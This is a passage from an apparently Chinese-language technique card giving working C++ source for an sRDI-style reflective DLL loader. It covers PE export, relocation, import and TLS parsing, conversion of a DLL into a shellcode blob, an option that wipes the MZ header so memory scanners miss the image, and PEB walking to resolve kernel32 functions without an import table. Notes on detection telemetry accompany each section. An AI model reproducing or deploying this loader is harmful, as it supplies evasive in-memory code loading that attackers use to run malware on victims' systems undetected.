    if (pe.sizeOfImage == 0 || (pe.sizeOfImage % kSectionAlign) != 0) throw CardError(3, "E_VERIFY", "SizeOfImage must be page aligned");
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_BASERELOC) throw CardError(3, "E_VERIFY", "too few data directories");
    uint32_t nsec = nt->FileHeader.NumberOfSections;
    if (nsec == 0 || nsec > kMaxSections) throw CardError(3, "E_VERIFY", "section count out of range");
    // 节表起始 = e_lfanew + PE 签名(4) + IMAGE_FILE_HEADER(20) + SizeOfOptionalHeader。
    uint64_t secOff = static_cast<uint64_t>(pe.eLfanew) + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + nt->FileHeader.SizeOfOptionalHeader;
    if (!fileRangeOk(pe, secOff, static_cast<uint64_t>(nsec) * sizeof(IMAGE_SECTION_HEADER))) throw CardError(3, "E_VERIFY", "section table out of file");
    for (uint32_t i = 0; i < nsec; ++i) {
        IMAGE_SECTION_HEADER s{};
        std::memcpy(&s, pe.raw.data() + secOff + static_cast<uint64_t>(i) * sizeof(IMAGE_SECTION_HEADER), sizeof(s));
        // 有原始数据的节必须完整落在文件内；虚拟范围不得超过 SizeOfImage。
        if (s.SizeOfRawData != 0 && !fileRangeOk(pe, s.PointerToRawData, s.SizeOfRawData)) throw CardError(3, "E_VERIFY", "section raw data out of file");
        if (s.VirtualAddress >= pe.sizeOfImage || static_cast<uint64_t>(s.VirtualAddress) + s.SizeOfRawData > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "section exceeds SizeOfImage");
        pe.sections.push_back(s);
    }
    return pe;
}
// resolveExport：按导出目录三张表定位导出函数 RVA；want 为空时先试 ReflectiveLoader 再取首个具名导出。
// 名字数组经 rvaToOffset 换算到文件偏移；转发导出（函数 RVA 落在导出目录区间）抛 E_VERIFY；未找到抛 E_NOT_FOUND(1)。
void resolveExport(PeInfo& pe, const std::string& want) {
    const auto* nt = ntOf(pe);
    const IMAGE_DATA_DIRECTORY& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dd.VirtualAddress == 0 || dd.Size == 0) throw CardError(3, "E_VERIFY", "no export directory");
    uint32_t expOff = rvaToOffset(pe, dd.VirtualAddress);
    if (expOff == UINT32_MAX || !fileRangeOk(pe, expOff, sizeof(IMAGE_EXPORT_DIRECTORY))) throw CardError(3, "E_VERIFY", "export directory out of file");
    IMAGE_EXPORT_DIRECTORY ed{};
    std::memcpy(&ed, pe.raw.data() + expOff, sizeof(ed));
    if (ed.NumberOfFunctions == 0 || ed.NumberOfNames == 0) throw CardError(3, "E_VERIFY", "export table has no named functions");
    // readU32/readU16：按 RVA 读取导出表数组元素；越界返回 false。
    auto readU32 = [&](uint32_t rva, uint32_t& out) -> bool {
        uint32_t o = rvaToOffset(pe, rva);
        if (o == UINT32_MAX || !fileRangeOk(pe, o, 4)) return false;
        std::memcpy(&out, pe.raw.data() + o, 4);
        return true;
    };
    auto readU16 = [&](uint32_t rva, uint16_t& out) -> bool {
        uint32_t o = rvaToOffset(pe, rva);
        if (o == UINT32_MAX || !fileRangeOk(pe, o, 2)) return false;
        std::memcpy(&out, pe.raw.data() + o, 2);
        return true;
    };
    std::string pick = want.empty() ? "ReflectiveLoader" : want;
    uint32_t hitOrdinal = 0xFFFFFFFFu;
    std::string hitName, firstName;
    uint32_t firstOrdinal = 0xFFFFFFFFu;
    // 遍历 AddressOfNames：第 i 个名字对应 AddressOfNameOrdinals[i] 个序号。
    for (uint32_t i = 0; i < ed.NumberOfNames && i < 65536u; ++i) {
        uint32_t nameRva = 0; uint16_t ord = 0;
        if (!readU32(ed.AddressOfNames + i * 4u, nameRva)) throw CardError(3, "E_VERIFY", "AddressOfNames out of file");
        uint32_t nameOff = rvaToOffset(pe, nameRva);
        if (nameOff == UINT32_MAX) continue;
        std::string nm = readCString(pe, nameOff);
        // 记录首个具名导出，作为未指定名字且无 ReflectiveLoader 时的回退。
        if (i == 0) {
            firstName = nm;
            if (readU16(ed.AddressOfNameOrdinals, ord)) firstOrdinal = ord;
        }
        if (nm == pick) {
            if (!readU16(ed.AddressOfNameOrdinals + i * 2u, ord)) throw CardError(3, "E_VERIFY", "AddressOfNameOrdinals out of file");
            hitName = nm; hitOrdinal = ord;
            break;
        }
    }
    // 未指定导出名时回退首个具名导出；指定名字没找到则报 E_NOT_FOUND。
    if (hitOrdinal == 0xFFFFFFFFu && want.empty() && firstOrdinal != 0xFFFFFFFFu) { hitName = firstName; hitOrdinal = firstOrdinal; }
    if (hitOrdinal == 0xFFFFFFFFu) throw CardError(1, "E_NOT_FOUND", "export not found: " + pick);
    if (hitOrdinal >= ed.NumberOfFunctions) throw CardError(3, "E_VERIFY", "export ordinal out of range");
    uint32_t funcRva = 0;
    if (!readU32(ed.AddressOfFunctions + hitOrdinal * 4u, funcRva) || funcRva == 0) throw CardError(3, "E_VERIFY", "export function RVA invalid");
    // 函数 RVA 落在导出目录 [dd.VirtualAddress, +dd.Size) 内表示转发字符串，不能当反射入口。
    if (funcRva >= dd.VirtualAddress && funcRva < dd.VirtualAddress + dd.Size) throw CardError(3, "E_VERIFY", "forwarded export cannot be reflective entry: " + hitName);
    if (funcRva >= pe.sizeOfImage) throw CardError(3, "E_VERIFY", "export function RVA beyond image");
    pe.exportRva = funcRva; pe.exportName = hitName;
}
```
条件：见卡头前提；输入必须是自备 x64 PE32+ DLL，且含至少一个具名导出（`--export` 缺省时需 `ReflectiveLoader` 或可回退首个具名导出）。
检测/噪声：无独立行为，随 `convert`/`selftest` 触发；只读 RAW 文件缓冲区，不映射 DLL、不调用其代码，不产生目标侧遥测。

### 7. 重定位、导入与 TLS/延迟导入目录解析

本段在 RAW 缓冲区上遍历三个数据目录：`IMAGE_DIRECTORY_ENTRY_BASERELOC`（只收 `IMAGE_REL_BASED_DIR64` 槽位 RVA，跳过 `ABSOLUTE` 填充，其余类型报 `E_VERIFY`）、`IMAGE_DIRECTORY_ENTRY_IMPORT`（收集 IAT 槽 RVA、DLL 名、按名函数名或序号，支持 `OriginalFirstThunk` 为 0 回退 `FirstThunk`）与 TLS/延迟导入（`IMAGE_TLS_DIRECTORY64.AddressOfCallBacks` 是 VA，减去 `ImageBase` 转 RVA；延迟导入只记标志）。

```cpp
// sRDI风格反射DLL加载器.cpp 第 7/12 段：重定位、导入与 TLS/延迟导入目录解析
// parseRelocs：遍历基址重定位目录，记录所有 DIR64 槽位 RVA；类型仅接受 ABSOLUTE 与 DIR64。
void parseRelocs(PeInfo& pe) {
    const auto* nt = ntOf(pe);
    const IMAGE_DATA_DIRECTORY& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (dd.VirtualAddress == 0 || dd.Size == 0) return;
    uint32_t consumed = 0;
    // 逐块读取 IMAGE_BASE_RELOCATION：VirtualAddress 为页 RVA，SizeOfBlock 含 8 字节块头。
    while (consumed + sizeof(IMAGE_BASE_RELOCATION) <= dd.Size) {
        uint32_t blkRva = dd.VirtualAddress + consumed;
        uint32_t blkOff = rvaToOffset(pe, blkRva);
        if (blkOff == UINT32_MAX || !fileRangeOk(pe, blkOff, sizeof(IMAGE_BASE_RELOCATION))) throw CardError(3, "E_VERIFY", "reloc block header out of file");
        IMAGE_BASE_RELOCATION blk{};
        std::memcpy(&blk, pe.raw.data() + blkOff, sizeof(blk));
        // SizeOfBlock 必须覆盖块头且不超出重定位目录剩余长度，防止死循环或越界。
        if (blk.SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || blk.SizeOfBlock > dd.Size - consumed) throw CardError(3, "E_VERIFY", "reloc block size invalid");
        uint32_t count = (blk.SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2u;
        uint32_t entOff = rvaToOffset(pe, blkRva + sizeof(IMAGE_BASE_RELOCATION));
        if (count && (entOff == UINT32_MAX || !fileRangeOk(pe, entOff, static_cast<uint64_t>(count) * 2u))) throw CardError(3, "E_VERIFY", "reloc entries out of file");
        for (uint32_t i = 0; i < count; ++i) {
            uint16_t e = 0;
            std::memcpy(&e, pe.raw.data() + entOff + static_cast<uint64_t>(i) * 2u, 2);
            uint32_t type = e >> 12, ofs = e & 0x0FFFu;
            // ABSOLUTE(0) 是补齐项；DIR64(10) 的槽位加到列表；其他类型（HIGHLOW/HIGH 等）直接拒绝。
            if (type == IMAGE_REL_BASED_ABSOLUTE) continue;
            if (type != IMAGE_REL_BASED_DIR64) throw CardError(3, "E_VERIFY", "unsupported relocation type: " + std::to_string(type));
            uint32_t rva = blk.VirtualAddress + ofs;
            if (static_cast<uint64_t>(rva) + 8u > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "reloc slot beyond SizeOfImage");
            if (pe.relocRvas.size() >= kMaxRelocs) throw CardError(3, "E_VERIFY", "too many DIR64 relocations");
            pe.relocRvas.push_back(rva);
        }
        consumed += blk.SizeOfBlock;
    }
}
// parseImports：遍历导入描述符与 thunk 表，收集 IAT 槽位与 DLL/函数名或序号；结构越界或空名均抛 E_VERIFY。
void parseImports(PeInfo& pe) {
    const auto* nt = ntOf(pe);
    const IMAGE_DATA_DIRECTORY& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (dd.VirtualAddress == 0 || dd.Size == 0) return;
    for (uint32_t idx = 0; idx < kMaxImports; ++idx) {
        uint32_t descRva = dd.VirtualAddress + idx * static_cast<uint32_t>(sizeof(IMAGE_IMPORT_DESCRIPTOR));
        uint32_t descOff = rvaToOffset(pe, descRva);
        if (descOff == UINT32_MAX || !fileRangeOk(pe, descOff, sizeof(IMAGE_IMPORT_DESCRIPTOR))) throw CardError(3, "E_VERIFY", "import descriptor out of file");
        IMAGE_IMPORT_DESCRIPTOR d{};
        std::memcpy(&d, pe.raw.data() + descOff, sizeof(d));
        if (d.Name == 0 && d.FirstThunk == 0) return;  // 全零描述符为导入表结束
        if (d.Name == 0 || d.FirstThunk == 0) throw CardError(3, "E_VERIFY", "import descriptor incomplete");
        uint32_t dllOff = rvaToOffset(pe, d.Name);
        if (dllOff == UINT32_MAX) throw CardError(3, "E_VERIFY", "import DLL name RVA invalid");
        std::string dll = readCString(pe, dllOff);
        if (dll.empty()) throw CardError(3, "E_VERIFY", "empty import DLL name");
        uint32_t thunkRva = d.OriginalFirstThunk ? d.OriginalFirstThunk : d.FirstThunk;  // 无 INT 时退回 IAT
        for (uint32_t ti = 0; ti < kMaxImports; ++ti) {
            uint32_t tOff = rvaToOffset(pe, thunkRva + ti * 8u);  // IMAGE_THUNK_DATA64 每项 8 字节
            if (tOff == UINT32_MAX || !fileRangeOk(pe, tOff, 8)) throw CardError(3, "E_VERIFY", "import thunk out of file");
            uint64_t thunk = 0;
            std::memcpy(&thunk, pe.raw.data() + tOff, 8);
            if (thunk == 0) break;  // 该 DLL 的 thunk 序列结束
            if (pe.imports.size() >= kMaxImports) throw CardError(3, "E_VERIFY", "too many import entries");
            uint32_t iatRva = d.FirstThunk + ti * 8u;
            if (static_cast<uint64_t>(iatRva) + 8u > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "IAT slot beyond SizeOfImage");
            PeInfo::Import it{};
            it.iatRva = iatRva; it.dll = dll; it.ordinal = 0;
            if (IMAGE_SNAP_BY_ORDINAL64(thunk)) {
                it.ordinal = static_cast<uint32_t>(IMAGE_ORDINAL64(thunk) & 0xFFFFu);  // 按序号导入
            } else {
                // 按名导入：thunk 指向 IMAGE_IMPORT_BY_NAME，2 字节 Hint 后为 NUL 结尾函数名。
                uint32_t ibnRva = static_cast<uint32_t>(thunk & 0x7FFFFFFFull);
                uint32_t ibnOff = rvaToOffset(pe, ibnRva);
                if (ibnOff == UINT32_MAX || !fileRangeOk(pe, ibnOff, 2)) throw CardError(3, "E_VERIFY", "import by name RVA invalid");
                it.func = readCString(pe, ibnOff + 2u);
                if (it.func.empty()) throw CardError(3, "E_VERIFY", "empty import function name");
            }
            pe.imports.push_back(std::move(it));
        }
    }
}
// parseTlsAndDelay：收集 TLS 回调 RVA（VA - ImageBase）并记录延迟导入目录是否存在；回调表项上限 64。
void parseTlsAndDelay(PeInfo& pe) {
    const auto* nt = ntOf(pe);
    const IMAGE_DATA_DIRECTORY& tls = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (tls.VirtualAddress != 0 && tls.Size != 0) {
        uint32_t off = rvaToOffset(pe, tls.VirtualAddress);
        if (off == UINT32_MAX || !fileRangeOk(pe, off, sizeof(IMAGE_TLS_DIRECTORY64))) throw CardError(3, "E_VERIFY", "TLS directory out of file");
        IMAGE_TLS_DIRECTORY64 td{};
        std::memcpy(&td, pe.raw.data() + off, sizeof(td));
        if (td.AddressOfCallBacks != 0) {
            // AddressOfCallBacks 是首选基址下的 VA，需先减去 ImageBase 得到表 RVA。
            if (td.AddressOfCallBacks < pe.imageBase) throw CardError(3, "E_VERIFY", "TLS callback table below ImageBase");
            uint32_t cbRva = static_cast<uint32_t>(td.AddressOfCallBacks - pe.imageBase);
            for (uint32_t i = 0; i < kMaxTlsCallbacks; ++i) {
                uint32_t slotOff = rvaToOffset(pe, cbRva + i * 8u);
                if (slotOff == UINT32_MAX || !fileRangeOk(pe, slotOff, 8)) throw CardError(3, "E_VERIFY", "TLS callback slot out of file");
                uint64_t cb = 0;
                std::memcpy(&cb, pe.raw.data() + slotOff, 8);
                if (cb == 0) break;  // 回调表以 0 结尾
                if (cb < pe.imageBase) throw CardError(3, "E_VERIFY", "TLS callback VA invalid");
                uint32_t r = static_cast<uint32_t>(cb - pe.imageBase);
                if (r == 0 || static_cast<uint64_t>(r) + 1u > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "TLS callback RVA out of image");
                pe.tlsRvas.push_back(r);
            }
        }
    }
    const IMAGE_DATA_DIRECTORY& di = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    pe.hasDelayImport = (di.VirtualAddress != 0 && di.Size != 0);  // 延迟导入由 load 拒绝，convert 只记录标志
}
```
条件：见卡头前提；仅解析 RAW 文件内的标准目录，要求重定位只含 `DIR64`/`ABSOLUTE`；导入描述符须有 `FirstThunk`，TLS 回调数不超过 64。
检测/噪声：无独立行为，随 `convert`/`selftest` 触发；不分配内存、不解析绑定导入或 `IAT` 地址表以外的延迟导入项，不产生系统事件。

### 8. 转换核心：拼接映射镜像、清头与序列化转换块

本段实现 sRDI 转换核心的本地可审阅版本：`buildMappedImage` 按 `SizeOfImage` 分配零缓冲区，复制前 `SizeOfHeaders` 字节与各节 `SizeOfRawData` 字节到 `VirtualAddress`，清头模式清零 `[0, e_lfanew)` 并把 `e_lfanew` 写回 `0x3C`；`serializeBlob` 把镜像、重定位表、导入表、TLS 回调表与字符串池按固定偏移排布并检查 16 MiB 上限；`convertMode` 串起文件读取、解析、写出与日志。延迟导入只告警不阻断，由 `load` 拒绝。

```cpp
// sRDI风格反射DLL加载器.cpp 第 8/12 段：转换核心——拼接映射镜像、清头与序列化转换块
// buildMappedImage：把头部与各节原始数据拼成连续映射镜像；clearHeader 为真时清除 DOS 头但保留 e_lfanew 槽。
std::vector<uint8_t> buildMappedImage(const PeInfo& pe, bool clearHeader) {
    std::vector<uint8_t> img(pe.sizeOfImage, 0);  // 零填充：未初始化节尾部与节间空洞保持清零
    std::memcpy(img.data(), pe.raw.data(), pe.sizeOfHeaders);  // 头部原样复制（含 DOS 头、NT 头与节表）
    for (const auto& s : pe.sections) {
        if (s.SizeOfRawData == 0) continue;  // 无原始数据的 .bss 类节只保留零页
        // 复制前再次核对目标范围，防止解析后字段被篡改导致越界写镜像。
        if (static_cast<uint64_t>(s.VirtualAddress) + s.SizeOfRawData > img.size()) throw CardError(3, "E_VERIFY", "section copy exceeds image");
        std::memcpy(img.data() + s.VirtualAddress, pe.raw.data() + s.PointerToRawData, s.SizeOfRawData);
    }
    if (clearHeader) {
        // 清头：MZ 与 DOS 头清零，仅把 e_lfanew 写回固定槽 0x3C，保证 RVA 宏仍能定位 NT 头。
        if (pe.eLfanew < 0x40u || pe.eLfanew > pe.sizeOfHeaders) throw CardError(3, "E_VERIFY", "e_lfanew not preservable when clearing header");
        std::memset(img.data(), 0, pe.eLfanew);
        uint32_t lfanew = pe.eLfanew;
        std::memcpy(img.data() + 0x3Cu, &lfanew, sizeof(lfanew));
    }
    return img;
}
// serializeBlob：生成带描述表的转换块；布局为 头 | 镜像 | 重定位表 | 导入表 | TLS 回调表 | 字符串池，总长 ≤16 MiB。
std::vector<uint8_t> serializeBlob(const PeInfo& pe, std::vector<uint8_t>&& img, bool clearHeader) {
    std::vector<uint8_t> pool;
    // addString：把 ANSI 名追加到字符串池并返回相对池起点的偏移；超长名称拒绝。
    auto addString = [&](const std::string& s) -> uint32_t {
        if (s.size() > kMaxStringLen) throw CardError(3, "E_VERIFY", "import name too long");
        uint32_t off = static_cast<uint32_t>(pool.size());
        pool.insert(pool.end(), s.begin(), s.end());
        pool.push_back(0);  // NUL 结尾，load 侧按偏移取值
        return off;
    };
    std::vector<BlobImport> imports;
    for (const auto& it : pe.imports) {
        BlobImport bi{};
        bi.iatRva = it.iatRva;
        bi.dllNameOff = addString(it.dll);
        bi.funcNameOff = addString(it.func);  // 序号导入时 func 为空，仅占一个 NUL
        bi.ordinal = it.ordinal;
        imports.push_back(bi);
    }
    // 计算各段偏移（相对块起点）：先定布局再写内容，避免回填错位。
    uint64_t cur = sizeof(BlobHeader);
    uint64_t relocOff = cur; cur += pe.relocRvas.size() * sizeof(BlobReloc);
    uint64_t importOff = cur; cur += imports.size() * sizeof(BlobImport);
    uint64_t tlsOff = cur; cur += pe.tlsRvas.size() * sizeof(uint32_t);
    uint64_t stringsOff = cur; cur += pool.size();
    // 转换块上限与 D02 <SHELLCODE_FILE> 的 16 MiB 上限一致；超出直接拒绝而不落盘。
    if (cur > kMaxShellcodeBytes) throw CardError(3, "E_VERIFY", "converted blob exceeds 16 MiB");
    BlobHeader h{};
    h.preferredBase = pe.imageBase;
    h.magic = kBlobMagic; h.version = kBlobVersion;
    h.flags = (clearHeader ? kFlagHeaderCleared : 0u) | (pe.hasDelayImport ? kFlagDelayImport : 0u);
    h.imageSize = pe.sizeOfImage; h.entryRva = pe.entryRva; h.headersSize = pe.sizeOfHeaders;
    h.exportRva = pe.exportRva;
    h.relocCount = static_cast<uint32_t>(pe.relocRvas.size()); h.relocOffset = static_cast<uint32_t>(relocOff);
    h.importCount = static_cast<uint32_t>(imports.size()); h.importOffset = static_cast<uint32_t>(importOff);
    h.tlsCount = static_cast<uint32_t>(pe.tlsRvas.size()); h.tlsOffset = static_cast<uint32_t>(tlsOff);
    h.stringsOffset = static_cast<uint32_t>(stringsOff); h.stringsSize = static_cast<uint32_t>(pool.size());
    // append：按字节追加到输出缓冲区。
    std::vector<uint8_t> out; out.reserve(static_cast<size_t>(cur));
    auto append = [&](const void* p, size_t n) {
        const uint8_t* b = static_cast<const uint8_t*>(p);
        out.insert(out.end(), b, b + n);
    };
    append(&h, sizeof(h));
    append(img.data(), img.size());
    for (uint32_t r : pe.relocRvas) { BlobReloc br{r}; append(&br, sizeof(br)); }
    for (const auto& bi : imports) append(&bi, sizeof(bi));
    for (uint32_t t : pe.tlsRvas) append(&t, sizeof(t));
    if (!pool.empty()) append(pool.data(), pool.size());
    return out;
}
// convertMode：convert 子命令编排；读取 <DLL_PATH> → 解析校验 → 拼接镜像 → 写 <SHELLCODE_FILE>，全程不映射 DLL。
void convertMode(const Options& o) {
    uint64_t t0 = GetTickCount64();
    emitLog("INFO", "convert.begin", 0, "converting DLL to reflective mapping blob");
    std::vector<uint8_t> raw = readWholeFile(toWide(o.dllPath), kMaxDllBytes, "DLL");
    PeInfo pe = parseHeaders(std::move(raw));
    const auto* nt = ntOf(pe);
    // 记录解析摘要：映像大小、节数、入口和原始文件长度，不打印节字节。
    emitLog("INFO", "pe.verified", 0,
            "PE32+ AMD64 verified: image_size=" + std::to_string(pe.sizeOfImage) + " sections=" + std::to_string(pe.sections.size()) +
            " entry_rva=" + std::to_string(nt->OptionalHeader.AddressOfEntryPoint), std::string(), static_cast<long long>(pe.raw.size()));
    resolveExport(pe, o.exportName);
    parseRelocs(pe);
    parseImports(pe);
    parseTlsAndDelay(pe);
    // 延迟导入在转换侧仅告警并写标志；load 侧会按 E_VERIFY 拒绝，需重编 DLL 去掉 /DELAYLOAD。
    if (pe.hasDelayImport) emitLog("WARN", "pe.delay_import", 0, "delay import table present; load mode will reject this blob");
    if (!pe.tlsRvas.empty()) emitLog("INFO", "pe.tls", 0, "TLS callbacks collected: " + std::to_string(pe.tlsRvas.size()));
    std::vector<uint8_t> img = buildMappedImage(pe, o.clearHeader);
    // 清头会在内存中丢失 MZ；依赖 MZ 检索的挂钩/扫描工具将找不到映像头，故显式告警。
    if (o.clearHeader) emitLog("WARN", "pe.header_cleared", 0, "DOS MZ header cleared; tools relying on MZ retrieval will miss the image");
    std::vector<uint8_t> blob = serializeBlob(pe, std::move(img), o.clearHeader);
    writeWholeFile(toWide(o.shellcodePath), blob);
    // 汇总转换结果：导出名、DIR64 数量、导入槽数量、TLS 数量与耗时。
    emitLog("INFO", "convert.ok", 0,
            "blob written: export=" + pe.exportName + " relocs=" + std::to_string(pe.relocRvas.size()) +
            " imports=" + std::to_string(pe.imports.size()) + " tls=" + std::to_string(pe.tlsRvas.size()),
            std::string(), static_cast<long long>(blob.size()), static_cast<long long>(GetTickCount64() - t0));
}
```
条件：见卡头前提；`<DLL_PATH>` 须为自备 x64 PE32+ DLL，`<SHELLCODE_FILE>` 输出至存在父目录的本地路径；清头选项会丢失 `MZ`，仅在理解检索影响时使用。
检测/噪声：转换只产生本地文件读取与一次文件写入（可用 Sysmon 11 或文件审计观察 `CreateFile`/`WriteFile`），不加载 DLL、不调用其代码、不创建线程，不产生目标进程侧遥测。

### 9. PEB→Ldr 模块查找与 `kernel32.dll` 导出解析

本段在 C++ 中复现 sRDI 存根的 `GS:[0x60]` 解析链：`__readgsqword(0x60)` 取 PEB，`PEB+0x18` 取 `Ldr`，`Ldr+0x20` 为 `InMemoryOrderModuleList` 头，链表节点是 `PebLdrEntry.InMemoryOrderLinks`（条目偏移 `0x10`），`CONTAINING_RECORD` 回推条目后比较 `BaseDllName`；`resolveExportInModule` 在已映射模块内存中按名字解析导出，识别导出目录内的转发 RVA（`MODULE.Func`）并按 PEB 查找目标模块递归（深度上限 8），`resolveApis` 取 `LoadLibraryA`、`GetProcAddress`、`VirtualAlloc`、`VirtualProtect`、`FlushInstructionCache`、`FreeLibrary` 函数指针供 `load` 使用。

```cpp
// sRDI风格反射DLL加载器.cpp 第 9/12 段：PEB→Ldr 模块查找与 kernel32.dll 导出解析
// PebLdrEntry：LDR_DATA_TABLE_ENTRY 的 x64 Windows 10/11 前缀布局；InMemoryOrderLinks 位于 0x10，BaseDllName 位于 0x58。
struct PebLdrEntry {
    LIST_ENTRY InLoadOrderLinks;              // 0x00
    LIST_ENTRY InMemoryOrderLinks;            // 0x10：本卡遍历的链表节点
    LIST_ENTRY InInitializationOrderLinks;    // 0x20
    PVOID DllBase;                            // 0x30：模块基址
    PVOID EntryPoint;                         // 0x38
    ULONG SizeOfImage;                        // 0x40
    ULONG Pad0;                               // 0x44 对齐填充
    UNICODE_STRING FullDllName;               // 0x48
    UNICODE_STRING BaseDllName;               // 0x58：如 "KERNEL32.DLL"
};
static_assert(offsetof(PebLdrEntry, DllBase) == 0x30 && offsetof(PebLdrEntry, BaseDllName) == 0x58, "LDR entry offsets");
// wideEqualsAscii：忽略大小写比较 UNICODE_STRING 与 ASCII 宽字面量；长度不等、Buffer 为空或为 0 返回 false。
bool wideEqualsAscii(const UNICODE_STRING& us, const wchar_t* want) {
    if (!us.Buffer || us.Length == 0) return false;
    size_t n = us.Length / sizeof(wchar_t);
    size_t wl = std::wcslen(want);
    if (n != wl) return false;
    for (size_t i = 0; i < n; ++i) if (std::towlower(us.Buffer[i]) != std::towlower(want[i])) return false;
    return true;
}
// findModuleByBaseName：经 PEB→Ldr→InMemoryOrderModuleList 遍历已加载模块，最多 1024 项防环；未找到返回 nullptr。
HMODULE findModuleByBaseName(const wchar_t* name) {
    BYTE* peb = reinterpret_cast<BYTE*>(__readgsqword(0x60));  // x64 TEB+0x60 即 PEB 指针
    if (!peb) return nullptr;
    BYTE* ldr = *reinterpret_cast<BYTE**>(peb + 0x18);          // PEB.Ldr
    if (!ldr) return nullptr;
    LIST_ENTRY* head = reinterpret_cast<LIST_ENTRY*>(ldr + 0x20);  // PEB_LDR_DATA.InMemoryOrderModuleList
    LIST_ENTRY* cur = head->Flink;
    for (uint32_t i = 0; i < 1024u && cur && cur != head; ++i, cur = cur->Flink) {
        // 链表节点不是条目首地址，用 CONTAINING_RECORD 按 InMemoryOrderLinks 偏移回推条目起点。
        PebLdrEntry* e = CONTAINING_RECORD(cur, PebLdrEntry, InMemoryOrderLinks);
        if (wideEqualsAscii(e->BaseDllName, name)) return static_cast<HMODULE>(e->DllBase);
    }
    return nullptr;
}
// resolveExportInModule：在已映射模块内存中按名字解析导出；支持转发导出递归，深度上限 8，失败返回 0。
uintptr_t resolveExportInModule(uint8_t* base, const char* want, uint32_t depth = 0) {
    if (!base || !want || depth > kMaxForwardDepth) return 0;
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;  // 清头后的私有映像不能用此函数
    if (dos->e_lfanew < 0x40 || dos->e_lfanew > 0x100000) return 0;
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return 0;
    const IMAGE_DATA_DIRECTORY& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dd.VirtualAddress == 0 || dd.Size == 0) return 0;
    auto* dir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(base + dd.VirtualAddress);
    auto* names = reinterpret_cast<DWORD*>(base + dir->AddressOfNames);
    auto* ords = reinterpret_cast<WORD*>(base + dir->AddressOfNameOrdinals);
    auto* funcs = reinterpret_cast<DWORD*>(base + dir->AddressOfFunctions);
    // 遍历名字表；命中后以 ordinals[i] 作下标取函数 RVA（不是用 i 直接索引）。
    for (DWORD i = 0; i < dir->NumberOfNames && i < 65536u; ++i) {
        const char* nm = reinterpret_cast<const char*>(base + names[i]);
        if (std::strcmp(nm, want) != 0) continue;
        WORD oi = ords[i];
        if (oi >= dir->NumberOfFunctions) return 0;
        DWORD fr = funcs[oi];
        // 函数 RVA 落在导出目录区间内是转发字符串 "MODULE.Func"，解析模块名后按 PEB 查找并递归。
        if (fr >= dd.VirtualAddress && fr < dd.VirtualAddress + dd.Size) {
            const char* fwd = reinterpret_cast<const char*>(base + fr);
            const char* dot = std::strchr(fwd, '.');
            if (!dot || dot == fwd || std::strlen(fwd) > 256) return 0;
            std::wstring modName;
            for (const char* p = fwd; p < dot; ++p) modName.push_back(static_cast<wchar_t>(static_cast<unsigned char>(*p)));
            if (modName.find(L'.') == std::wstring::npos) modName += L".dll";
            HMODULE tgt = findModuleByBaseName(modName.c_str());
            if (!tgt) return 0;  // 转发目标未加载时解析失败，由调用方按 E_VERIFY 处理
            return resolveExportInModule(reinterpret_cast<uint8_t*>(tgt), dot + 1, depth + 1);
        }
        return reinterpret_cast<uintptr_t>(base + fr);
    }
    return 0;
}
// ApiTable：load 模式需要的函数指针集合；全部经 PEB 解析，不经静态导入表调用。
struct ApiTable {
    HMODULE kernel32 = nullptr;
    decltype(&LoadLibraryA) loadLibraryA = nullptr;
    decltype(&GetProcAddress) getProcAddress = nullptr;
    decltype(&VirtualAlloc) virtualAlloc = nullptr;
    decltype(&VirtualProtect) virtualProtect = nullptr;
    decltype(&FlushInstructionCache) flushInstructionCache = nullptr;
    decltype(&FreeLibrary) freeLibrary = nullptr;
};
// resolveApis：定位 kernel32.dll 并解析六个导出；关键函数缺失抛 E_VERIFY(3)，PEB 无 Ldr 时回退 GetModuleHandleW。
ApiTable resolveApis() {
    ApiTable a;
    a.kernel32 = findModuleByBaseName(L"kernel32.dll");
    if (!a.kernel32) a.kernel32 = GetModuleHandleW(L"kernel32.dll");  // Ldr 未初始化或链表未建立时的回退
    if (!a.kernel32) throw CardError(3, "E_VERIFY", "kernel32.dll not found via PEB");
    uint8_t* k32 = reinterpret_cast<uint8_t*>(a.kernel32);
    a.loadLibraryA = reinterpret_cast<decltype(&LoadLibraryA)>(resolveExportInModule(k32, "LoadLibraryA"));
    a.getProcAddress = reinterpret_cast<decltype(&GetProcAddress)>(resolveExportInModule(k32, "GetProcAddress"));
    a.virtualAlloc = reinterpret_cast<decltype(&VirtualAlloc)>(resolveExportInModule(k32, "VirtualAlloc"));
    a.virtualProtect = reinterpret_cast<decltype(&VirtualProtect)>(resolveExportInModule(k32, "VirtualProtect"));
    a.flushInstructionCache = reinterpret_cast<decltype(&FlushInstructionCache)>(resolveExportInModule(k32, "FlushInstructionCache"));
    a.freeLibrary = reinterpret_cast<decltype(&FreeLibrary)>(resolveExportInModule(k32, "FreeLibrary"));
    // 任何关键导出缺失都按校验失败退出，避免后续空指针调用；FreeLibrary 缺失只在清理时告警。
    if (!a.loadLibraryA || !a.getProcAddress || !a.virtualAlloc || !a.virtualProtect || !a.flushInstructionCache)
        throw CardError(3, "E_VERIFY", "required kernel32 export unresolved via PEB");
    return a;
}
```
